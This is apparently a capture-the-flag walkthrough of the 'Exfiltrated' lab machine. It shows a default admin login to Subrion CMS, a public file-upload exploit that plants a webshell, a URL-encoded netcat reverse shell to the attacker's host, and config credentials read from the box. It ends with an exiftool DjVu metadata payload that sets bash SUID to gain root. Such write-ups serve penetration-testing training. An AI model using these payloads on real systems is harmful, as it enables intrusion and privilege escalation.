## Initial Foothold

Port scan `192.168.197.163`
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 c1:99:4b:95:22:25:ed:0f:85:20:d3:63:b4:48:bb:cf (RSA)
|   256 0f:44:8b:ad:ad:95:b8:22:6a:f0:36:ac:19:d0:0e:f3 (ECDSA)
|_  256 32:e1:2a:6c:cc:7c:e6:3e:23:f4:80:8d:33:ce:9b:3a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Did not follow redirect to http://exfiltrated.offsec/
| http-robots.txt: 7 disallowed entries 
| /backup/ /cron/? /front/ /install/ /panel/ /tmp/ 
|_/updates/
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-favicon: Unknown favicon MD5: 09BDDB30D6AE11E854BFF82ED638542B
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
Ports
- 80 (web) - robots.txt, subrion cms site.
```
http://exfiltrated.offsec/robots.txt
User-agent: *
Disallow: /backup/
Disallow: /cron/?
Disallow: /front/
Disallow: /install/
Disallow: /panel/
Disallow: /tmp/
Disallow: /updates/
```

Nothing from the robots.txt directories. For the cms site, tried `admin:admin` and logged in. 
Subrion CMS v 4.2.1 has an RCE exploit on exploitdb. Subrion CMS 4.2.1 - Authenticated Arbitrary File Upload / Remote Code Execution (RCE) 
https://www.exploit-db.com/exploits/49876

We downloaded the python exploit and ran it to get a reverse shell.
```
┌──(kali㉿kali)-[~/offsec/exfiltrated]
└─$ python3 49876.py -u http://exfiltrated.offsec/panel/ -l admin -p admin
[+] SubrionCMS 4.2.1 - File Upload Bypass to RCE - CVE-2018-19422 

[+] Trying to connect to: http://exfiltrated.offsec/panel/
[+] Success!
[+] Got CSRF token: aMkjUHeGkvTHmV7qBrwXMIwSRvZUoRxvsBHFJxFZ
[+] Trying to log in...
[+] Login Successful!

[+] Generating random name for Webshell...
[+] Generated webshell name: liaosnzdufxcfsj

[+] Trying to Upload Webshell..
[+] Upload Success... Webshell path: http://exfiltrated.offsec/panel/uploads/liaosnzdufxcfsj.phar 
```

Shell was very weird as we cannot do anything to get another reverse shell.
```
x = session.get(url_clean + shell_name + '.phar?cmd='+cmd+'')
```

Turns out line 113 shows that we are just inputting the commands into a webpage so its more of a web request. So, we needed to url encode our reverse shell command like such.
```
$ rm%20%2Ftmp%2Ff%3Bmkfifo%20%2Ftmp%2Ff%3Bcat%20%2Ftmp%2Ff%7C%2Fbin%2Fsh%20-i%202%3E%261%7Cnc%20192.168.45.160%204444%20%3E%2Ftmp%2Ff
```

Caught reverse shell on penelope port 4444.

Google `where to find config in subrion cms` as netstat -tulpn shows a mysql database.
```
www-data@exfiltrated:/var/www/html/subrion/includes$ cat config.inc.php 
<?php
/*
 * Subrion Open Source CMS 4.2.1
 * Config file generated on 10 June 2021 12:04:54
 */

define('INTELLI_CONNECT', 'mysqli');
define('INTELLI_DBHOST', 'localhost');
define('INTELLI_DBUSER', 'subrionuser');
define('INTELLI_DBPASS', 'target100');
define('INTELLI_DBNAME', 'subrion');
define('INTELLI_DBPORT', '3306');
define('INTELLI_DBPREFIX', 'sbr421_');

define('IA_SALT', '#5A7C224B51');

// debug mode: 0 - disabled, 1 - enabled
define('INTELLI_DEBUG', 0);
```

Login to the database but found nothing.
```
www-data@exfiltrated:/var/www/html/subrion/includes$ mysql -u subrionuser -p -h localhost --skip-ssl
Enter password: target100
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 4882
Server version: 10.3.29-MariaDB-0ubuntu0.20.04.1 Ubuntu 20.04

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases
    -> ;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| subrion            |
+--------------------+
2 rows in set (0.001 sec)

MariaDB [(none)]> use subrion;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [subrion]> show tables;
+-------------------------------------+
| Tables_in_subrion                   |
+-------------------------------------+
| sbr421_acl_objects                  |
| sbr421_acl_privileges               |
| sbr421_admin_actions                |
| sbr421_admin_pages                  |
| sbr421_admin_pages_groups           |
| sbr421_api_tokens                   |
| sbr421_blocks                       |
| sbr421_blog_entries                 |
| sbr421_blog_entries_tags            |
| sbr421_blog_tags                    |
| sbr421_config                       |
| sbr421_config_custom                |
| sbr421_config_groups                |
| sbr421_cron                         |
| sbr421_currencies                   |
| sbr421_email_templates              |
| sbr421_favorites                    |
| sbr421_fields                       |
| sbr421_fields_groups                |
| sbr421_fields_image_types           |
| sbr421_fields_pages                 |
| sbr421_fields_relations             |
| sbr421_fields_tree_nodes            |
| sbr421_file_types                   |
| sbr421_hooks                        |
| sbr421_image_types                  |
| sbr421_image_types_filetypes        |
| sbr421_invoices                     |
| sbr421_invoices_items               |
| sbr421_items                        |
| sbr421_items_pages                  |
| sbr421_language                     |
| sbr421_languages                    |
| sbr421_logs                         |
| sbr421_members                      |
| sbr421_members_auth_providers       |
| sbr421_menus                        |
| sbr421_migrations                   |
| sbr421_modules                      |
| sbr421_objects_pages                |
| sbr421_online                       |
| sbr421_pages                        |
| sbr421_payment_gateways             |
| sbr421_payment_gateways_ipn_log     |
| sbr421_payment_plans                |
| sbr421_payment_plans_options        |
| sbr421_payment_plans_options_values |
| sbr421_payment_subscriptions        |
| sbr421_payment_transactions         |
| sbr421_positions                    |
| sbr421_search                       |
| sbr421_usergroups                   |
| sbr421_views_log                    |
+-------------------------------------+
53 rows in set (0.000 sec)
```

Crontab shows that it is running /opt/image-exif.sh
```
www-data@exfiltrated:/var/www/html/subrion/includes$ cat /etc/crontab; ls -la /etc/cron.*
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
* *     * * *   root    bash /opt/image-exif.sh

```

Seems like its running against a jpg image in /uploads
Our exiftool version is 11.88.
```
www-data@exfiltrated:/var/www/html/subrion/includes$ cat /opt/image-exif.sh
#! /bin/bash
#07/06/18 A BASH script to collect EXIF metadata 

echo -ne "\\n metadata directory cleaned! \\n\\n"


IMAGES='/var/www/html/subrion/uploads'

META='/opt/metadata'
FILE=`openssl rand -hex 5`
LOGFILE="$META/$FILE"

echo -ne "\\n Processing EXIF metadata now... \\n\\n"
ls $IMAGES | grep "jpg" | while read filename; 
do 
    exiftool "$IMAGES/$filename" >> $LOGFILE 
done

echo -ne "\\n\\n Processing is finished! \\n\\n\\n"

www-data@exfiltrated:/var/www/html/subrion/includes$ exiftool -ver
11.88
```

We google and find out that exiftool is vulnerable to CVE-2021-22204 (code execution through DjVu metadata), versions 7.44 to 12.23 are affected.


## Privesc

Make dvju file and change it to a jpg.
```
sudo apt install djvulibre-bin

nano exploit
(metadata "\c${system('chmod +s /bin/bash')};")

djvumake exploit.djvu INFO=0,0 BGjp=/dev/null ANTa=exploit

mv exploit.djvu exploit.jpg
```

Upload it and the script picks up the jpg and does exiftool against it which runs the payload. We set bash SUID and ran bash -p to get root.
```
www-data@exfiltrated:/var/www/html/subrion/includes$ cd ../uploads
www-data@exfiltrated:/var/www/html/subrion/uploads$ wget 192.168.45.160/exploit.jpg
--2026-12-16 14:19:31--  http://192.168.45.160/exploit.jpg
Connecting to 192.168.45.160:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 98 [image/jpeg]
Saving to: ‘exploit.jpg’

exploit.jpg                            100%[============================================================================>]      98  --.-KB/s    in 0.006s  

2026-12-16 14:19:31 (15.5 KB/s) - ‘exploit.jpg’ saved [98/98]

www-data@exfiltrated:/var/www/html/subrion/uploads$ ls -lah /bin/bash
-rwxr-xr-x 1 root root 1.2M Jun 18  2020 /bin/bash
www-data@exfiltrated:/var/www/html/subrion/uploads$ ls -lah /bin/bash
-rwsr-sr-x 1 root root 1.2M Jun 18  2020 /bin/bash
www-data@exfiltrated:/var/www/html/subrion/uploads$ bash -p
bash-5.0# whoami
root
```